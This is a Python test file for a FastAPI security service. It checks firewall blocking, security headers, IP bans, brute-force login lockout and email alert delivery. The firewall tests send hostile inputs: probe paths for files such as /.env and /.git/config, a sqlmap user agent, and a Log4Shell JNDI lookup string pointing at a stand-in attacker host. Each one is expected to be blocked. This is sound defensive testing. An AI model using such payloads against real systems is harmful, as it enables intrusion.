"""Security hardening, L7 WAF, brute-force lockout & critical email alert tests (v3.7.0)."""

from __future__ import annotations

from fastapi.testclient import TestClient

from server import config
from server.auth import brute_force_guard, rate_limiter
from server.database import db_conn, init_db, set_db_path
from server.main import app
from server.notifications import email_alerts


def test_l7_waf_and_security_headers(tmp_path):
    set_db_path(tmp_path / "waf.db")
    rate_limiter.reset()
    brute_force_guard.reset()
    init_db()

    with TestClient(app) as client:
        ok = client.get("/healthz")
        assert ok.status_code == 200
        assert ok.headers["strict-transport-security"].startswith("max-age=31536000")
        assert ok.headers["cross-origin-opener-policy"] == "same-origin"
        assert ok.headers["cross-origin-resource-policy"] == "same-origin"
        assert ok.headers["x-content-type-options"] == "nosniff"

        for bad_path in ("/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/", "/actuator/env"):
            r = client.get(bad_path)
            assert r.status_code == 403, f"Expected WAF 403 for {bad_path}, got {r.status_code}"

        r_ua = client.get("/healthz", headers={"User-Agent": "sqlmap/1.7"})
        assert r_ua.status_code == 403

        r_jndi = client.get("/healthz?q=${jndi:ldap://evil.example/x}")
        assert r_jndi.status_code == 403


def test_blocked_ip_and_bruteforce_lockout(tmp_path):
    from server.database import db_conn, new_id, utcnow
    from server.main import _blocked_ip_cache

    set_db_path(tmp_path / "bf.db")
    rate_limiter.reset()
    brute_force_guard.reset()
    init_db()
    _blocked_ip_cache["ts"] = 0.0

    with TestClient(app) as client:
        with db_conn() as conn:
            oid = conn.execute("SELECT id FROM organizations LIMIT 1").fetchone()["id"]
            conn.execute(
                "INSERT INTO blocked_ips (id, org_id, ip_address, reason, source, created_at) VALUES (?, ?, '203.0.113.55', 'test', 'manual', ?)",
                (new_id("blk"), oid, utcnow()),
            )
        _blocked_ip_cache["ts"] = 0.0

        banned = client.get("/", headers={"CF-Connecting-IP": "203.0.113.55"})
        assert banned.status_code == 403

        # 5 failed logins from external IP -> lockout HTTP 429 on 5th & subsequent attempt
        attacker = {"CF-Connecting-IP": "198.51.100.77"}
        for i in range(config.BRUTE_FORCE_MAX_FAILS - 1):
            r = client.post("/api/auth/login", headers=attacker, json={"email": "admin@ertechlab.com", "password": "wrong-password"})
            assert r.status_code == 401
        tripped = client.post("/api/auth/login", headers=attacker, json={"email": "admin@ertechlab.com", "password": "wrong-password"})
        assert tripped.status_code == 429
        locked = client.post("/api/auth/login", headers=attacker, json={"email": config.BOOTSTRAP_ADMIN_EMAIL, "password": config.BOOTSTRAP_ADMIN_PASSWORD})
        assert locked.status_code in (403, 429)


def test_email_alerts_config_redaction_and_delivery(tmp_path, monkeypatch):
    set_db_path(tmp_path / "eml.db")
    rate_limiter.reset()
    brute_force_guard.reset()
    init_db()

    sent_payloads = []

    class FakeResp:
        status_code = 200
        text = '{"ok":true}'

    class FakeClient:
        def __init__(self, **kw):
            pass

        def __enter__(self):
            return self

        def __exit__(self, *a):
            pass

        def post(self, url, json=None, headers=None):
            sent_payloads.append({"url": url, "json": json, "headers": headers})
            return FakeResp()

    monkeypatch.setattr(email_alerts.httpx, "Client", FakeClient)
    monkeypatch.setattr(config, "EMAIL_RELAY_URL", "https://relay.example.com")
    monkeypatch.setattr(config, "EMAIL_RELAY_KEY", "super-secret-relay-key")

    with TestClient(app) as client:
        assert client.post(
            "/api/auth/login",
            json={"email": config.BOOTSTRAP_ADMIN_EMAIL, "password": config.BOOTSTRAP_ADMIN_PASSWORD},
        ).status_code == 200

        cfg = client.get("/api/alerts/email/config").json()["config"]
        assert cfg["recipient_email"] == "efrain.acetech@gmail.com"
        assert cfg["relay_configured"] is True
        assert "relay_key" not in cfg and "super-secret-relay-key" not in str(cfg)

        test_r = client.post("/api/alerts/email/test")
        assert test_r.status_code == 200
        assert len(sent_payloads) == 1
        assert sent_payloads[0]["headers"]["X-Aegis-Mail-Key"] == "super-secret-relay-key"

        hist = client.get("/api/alerts/email/history").json()["history"]
        assert len(hist) == 1 and hist[0]["status"] == "sent"

        hs = client.get("/api/hardening/status").json()
        assert hs["email_active"] is True
        assert len(hs["checks"]) >= 6

        # Cooldown deduplication suppresses duplicate non-forced alert (test in legacy immediate mode)
        with db_conn() as conn:
            conn.execute("UPDATE email_alert_configs SET alert_mode = 'all_above_min', cooldown_sec = 1800 WHERE org_id = ?", (cfg["org_id"],))
        with email_alerts._cooldown_lock:
            email_alerts._cooldown_map.clear()
        first = email_alerts.send_security_alert_email(cfg["org_id"], severity="critical", category="test", title="Dup Alert")
        second = email_alerts.send_security_alert_email(cfg["org_id"], severity="critical", category="test", title="Dup Alert")
        assert first["ok"] is True and second.get("skipped") is True and second.get("reason") == "cooldown"
